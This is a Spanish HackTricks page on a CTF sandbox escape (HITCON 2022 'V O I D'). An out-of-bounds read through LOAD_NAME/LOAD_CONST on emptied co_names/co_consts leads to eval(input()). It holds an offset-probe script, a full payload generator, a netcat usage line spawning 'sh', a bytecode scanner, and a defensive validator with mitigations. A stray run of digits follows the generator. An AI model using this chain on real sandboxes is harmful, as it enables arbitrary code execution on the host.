# <span class="translation-source-anchor" id="load_name--load_const-opcode-oob-read"></span>Lectura fuera de límites (OOB) de los opcodes LOAD_NAME / LOAD_CONST

{{#include ../../../banners/hacktricks-training.md}}

Esta página adapta la solución y la cadena de explotación originales de «V O I D» de Splitline para HITCON CTF 2022.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="tldr"></span>En resumen <a href="#tldr-2" id="tldr-2"></a>

Un operando de `LOAD_NAME` o `LOAD_CONST` puede leer fuera de una tupla `co_names` o `co_consts` acortada deliberadamente. En este desafío, se usan nombres ficticios inaccesibles hasta que una entrada cercana contiene un atributo útil, como `__getattribute__`.<sup>[[1]](#references)</sup>

El resto del payload reutiliza ese nombre recuperado para crear una salida del sandbox.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="overview"></span>Descripción general <a href="#overview-1" id="overview-1"></a>

El envoltorio del desafío es breve y compila una expresión antes de evaluarla:<sup>[[1]](#references)</sup>

```python
source = input('>>> ')
if len(source) > 13337: exit(print(f"{'L':O<13337}NG"))
code = compile(source, '∅', 'eval').replace(co_consts=(), co_names=())
print(eval(code, {'__builtins__': {}}))
```

La entrada se compila en un objeto de código de Python; después, el envoltorio reemplaza sus `co_consts` y `co_names` por tuplas vacías antes de llamar a `eval`.<sup>[[1]](#references)[[5]](#references)</sup>

Toda instrucción generada que siga indexando una de esas tablas puede bloquear el intérprete o exponer un puntero a un objeto adyacente, según la compilación.<sup>[[1]](#references)</sup>

### Lectura fuera de límites <a href="#out-of-bound-read" id="out-of-bound-read"></a>

¿Cómo se produce el fallo de segmentación?

Para una expresión de lista como `[a, b, c]`, el compilador emite instrucciones `LOAD_NAME` con operandos consecutivos:<sup>[[1]](#references)[[2]](#references)</sup>

```
  1           0 LOAD_NAME                0 (a)
              2 LOAD_NAME                1 (b)
              4 LOAD_NAME                2 (c)
              6 BUILD_LIST               3
              8 RETURN_VALUE
```

Si se reemplaza `co_names` por `()`, el bytecode conserva `LOAD_NAME 2`; por tanto, un acceso a la tupla sin comprobaciones puede obtener un puntero fuera de ella en lugar de generar `IndexError`.<sup>[[1]](#references)[[3]](#references)</sup>

`LOAD_NAME` y `LOAD_CONST` son las primitivas fundamentales en este caso: sus operandos enteros seleccionan entradas de `co_names` y `co_consts`, respectivamente.<sup>[[1]](#references)[[2]](#references)</sup>

En el despachador de CPython, `LOAD_CONST` recupera la entrada seleccionada de la tupla y la apila; las compilaciones de lanzamiento usan un acceso a la tupla sin comprobaciones:<sup>[[3]](#references)</sup>

```c
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

Prueba operandos crecientes de `LOAD_NAME` en el intérprete objetivo para localizar entradas útiles. Splitline observó desplazamientos útiles superiores a 700 en el entorno del desafío, pero la disposición depende de la compilación; un depurador puede ayudar a inspeccionar la memoria circundante.<sup>[[1]](#references)</sup>

### Generación del exploit <a href="#generating-the-exploit" id="generating-the-exploit"></a>

Cuando un desplazamiento produzca un nombre útil, coloca la consulta fuera de límites en una expresión inalcanzable y referencia la misma posición de `co_names` desde un acceso a atributo alcanzable.<sup>[[1]](#references)</sup>

Por ejemplo, si el desplazamiento 5 produce `__getattribute__`, conserva ese nombre en la posición 5 mientras la rama falsa realiza la consulta útil:<sup>[[1]](#references)</sup>

```python
[a,b,c,d,e,__getattribute__] if [] else [
    [].__getattribute__
    # you can get the __getattribute__ method of list object now!
]
```

> El texto recuperado no tiene por qué ser `__getattribute__`; cualquier identificador que sirva para el payload puede ocupar esa posición.<sup>[[1]](#references)</sup>

El compilador reutiliza una posición de `co_names` para las apariciones repetidas de un mismo nombre, como muestra el desensamblado:<sup>[[1]](#references)[[2]](#references)</sup>

```python
              0 BUILD_LIST               0
              2 POP_JUMP_IF_FALSE       20
        >>    4 LOAD_NAME                0 (a)
        >>    6 LOAD_NAME                1 (b)
        >>    8 LOAD_NAME                2 (c)
        >>   10 LOAD_NAME                3 (d)
        >>   12 LOAD_NAME                4 (e)
        >>   14 LOAD_NAME                5 (__getattribute__)
             16 BUILD_LIST               6
             18 RETURN_VALUE
             20 BUILD_LIST               0
        >>   22 LOAD_ATTR                5 (__getattribute__)
             24 BUILD_LIST               1
             26 RETURN_VALUE
```

Como `LOAD_ATTR` también resuelve su nombre mediante `co_names`, la rama alcanzable puede reutilizar esa posición; las notas de versión de más abajo describen los operandos empaquetados en las versiones más recientes de CPython.<sup>[[1]](#references)[[2]](#references)</sup>

Es posible generar enteros pequeños no negativos mediante expresiones booleanas sin constantes:<sup>[[1]](#references)</sup>

- 0: no \[\[]]
- 1: no \[]
- 2: (no \[]) + (no \[])
- ...

### <span class="translation-source-anchor" id="exploit-script"></span>Script de explotación <a href="#exploit-script-1" id="exploit-script-1"></a>

El exploit original usaba nombres en lugar de constantes para respetar el límite de longitud del reto.<sup>[[1]](#references)</sup>

Este auxiliar busca desplazamientos de nombres candidatos construyendo un objeto de código con una tupla `co_names` vacía.<sup>[[1]](#references)</sup>

```python
from types import CodeType
from opcode import opmap
from sys import argv


class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k


if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), '<sandbox>', '<eval>', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

El generador siguiente asigna nombres a los desplazamientos recuperados y emite el payload a nivel de código fuente.<sup>[[1]](#references)</sup>

```python
import sys
import unicodedata


class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'


_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var


source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565758596061626364656667686970717273
```

A grandes rasgos, el payload generado obtiene las variables globales de una función, recupera `builtins` y llama a `eval(input())`.<sup>[[1]](#references)</sup>

```python
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
  getattr(
    getattr(
      [].__getattribute__('__class__'),
    '__base__'),
  '__subclasses__'
  )()[-2],
'__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

---

### <span class="translation-source-anchor" id="version-notes-and-affected-opcodes-python-311313"></span>Notas de versión y opcodes afectados (Python 3.11–3.13)

- En CPython 3.11–3.13, las instrucciones siguen usando operandos enteros para indexar las tablas de constantes y nombres del objeto de código. Si alguna de las tuplas es más corta que el índice al que se hace referencia, un acceso sin comprobación puede leer un puntero a un objeto adyacente y provocar un fallo o actuar sobre él; el comportamiento exacto depende de la compilación del intérprete.<sup>[[2]](#references)[[3]](#references)</sup>
  - `LOAD_CONST consti` y (a partir de 3.12) `RETURN_CONST consti` leen `co_consts[consti]`.<sup>[[2]](#references)</sup>
  - Entre las instrucciones que usan directamente la tabla de nombres están `LOAD_NAME`, `STORE_NAME`, `DELETE_NAME`, `STORE_GLOBAL`, `DELETE_GLOBAL`, `IMPORT_NAME`, `IMPORT_FROM`, `STORE_ATTR`, `DELETE_ATTR`, y (a partir de 3.12) `LOAD_FROM_DICT_OR_GLOBALS`.<sup>[[2]](#references)</sup>
  - `LOAD_GLOBAL namei` y `LOAD_ATTR namei` usan `co_names[namei >> 1]`; el bit menos significativo controla el comportamiento documentado de NULL/método. (A partir de 3.12) `LOAD_SUPER_ATTR namei` usa `co_names[namei >> 2]` y empaqueta dos indicadores en sus bits menos significativos.<sup>[[2]](#references)</sup>
- Python 3.11+ introdujo cachés adaptativas/en línea que añaden entradas `CACHE` ocultas entre instrucciones. El bytecode creado manualmente debe tener en cuenta esas entradas al construir `co_code`.<sup>[[2]](#references)</sup>

Consecuencia práctica: la disposición del bytecode y los desplazamientos recuperados dependen de la versión y la compilación. Prueba la técnica y cualquier payload generado en la versión de CPython de destino antes de confiar en ellos.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="quick-scanner-for-useful-oob-indexes-311312-compatible"></span>Escáner rápido de índices OOB útiles (compatible con 3.11+/3.12+)

Si prefieres sondear objetos interesantes directamente desde el bytecode, en lugar de hacerlo desde código fuente de alto nivel, puedes generar objetos de código mínimos y probar índices por fuerza bruta. El auxiliar siguiente inserta cachés en línea según los metadatos `dis` del intérprete de destino.<sup>[[2]](#references)</sup>

```python
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),          # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

Notas
- Para sondear nombres, sustituye `LOAD_CONST` por `LOAD_NAME`/`LOAD_GLOBAL`/`LOAD_ATTR` y ajusta el uso de la pila y el operando empaquetado para el opcode de destino.<sup>[[2]](#references)</sup>
- Usa `EXTENDED_ARG` o varios bytes de `arg` para alcanzar índices >255 si hace falta. Este auxiliar emite solo el byte bajo del operando, así que los índices mayores requieren construir bytes sin procesar o usar varias cargas.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="minimal-bytecode-only-rce-pattern-co_consts-oob--builtins--evalinput"></span>Patrón mínimo de RCE solo con bytecode (OOB en co_consts → builtins → eval/input)

Una vez que identifiques un índice de `co_consts` que se resuelva en el módulo builtins, puedes reconstruir `eval(input())` sin `co_names` manipulando la pila. El material oficial de `awpcode` del B01lers CTF 2024 documenta este mismo patrón de lectura OOB.<sup>[[4]](#references)</sup>

```python
# Build co_code that:
# 1) LOAD_CONST <builtins_idx> → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

Este enfoque basado únicamente en la pila resulta útil cuando un reto te da control directo sobre `co_code`, pero impone `co_consts=()` y `co_names=()`; evita los trucos a nivel de código fuente y permite mantener pequeños los payloads mediante operaciones de pila de bytecode y constructores de tuplas.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="defensive-checks-and-mitigations-for-sandboxes"></span>Comprobaciones defensivas y mitigaciones para los entornos aislados

Si escribes un entorno aislado de Python que compila o evalúa código no confiable, no confíes en que CPython compruebe los límites de los índices de tupla usados por el bytecode. Valida los objetos de código antes de ejecutarlos.<sup>[[2]](#references)[[3]](#references)</sup>

Validador práctico (rechaza el acceso fuera de límites a co_consts/co_names).<sup>[[2]](#references)</sup>

```python
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, '<sandbox>', 'exec')
# c = c.replace(co_consts=(), co_names=())       # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

Ideas adicionales para mitigar el riesgo
- No permitas `CodeType.replace(...)` arbitrarios sobre entradas no confiables, o añade comprobaciones estructurales estrictas al objeto de código resultante.
- Considera ejecutar el código no confiable en un proceso separado con aislamiento a nivel del sistema operativo (seccomp, objetos de trabajo, contenedores), en lugar de confiar en la semántica de CPython.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Artículo de Splitline sobre «V O I D» de HITCON CTF 2022 (origen de esta técnica y cadena de explotación de alto nivel)](https://blog.splitline.tw/hitcon-ctf-2022/)
- [2] [Documentación de `dis` de Python 3.13 (índices de bytecode, operandos de nombre empaquetados y cachés en línea)](https://docs.python.org/3.13/library/dis.html)
- [3] [Macros de acceso a tuplas de CPython 3.13.5 (`GETITEM`)](https://github.com/python/cpython/blob/v3.13.5/Python/ceval_macros.h#L133-L143)
- [4] [Artículo sobre el desafío `awpcode` de B01lers CTF 2024 (CygnusX)](https://github.com/b01lers/b01lers-ctf-2024-public/tree/main/misc/awpcode)
- [5] [API de C de Python: objetos de código](https://docs.python.org/3/c-api/code.html)

{{#include ../../../banners/hacktricks-training.md}}
